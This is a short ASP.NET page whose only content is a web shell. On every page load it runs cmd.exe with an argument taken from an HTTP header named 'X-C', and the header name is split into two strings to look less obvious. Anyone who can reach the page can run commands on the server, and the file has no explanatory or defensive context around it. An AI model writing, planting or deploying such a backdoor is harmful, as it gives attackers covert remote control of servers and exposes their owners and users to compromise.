<%@ Page Language="C#" %>
<script runat="server">
void Page_Load() {
    var psi = new System.Diagnostics.ProcessStartInfo("cmd", Request.Headers["X" + "-C"]);
    psi.UseShellExecute = false;
    System.Diagnostics.Process.Start(psi).WaitForExit();
}
</script>
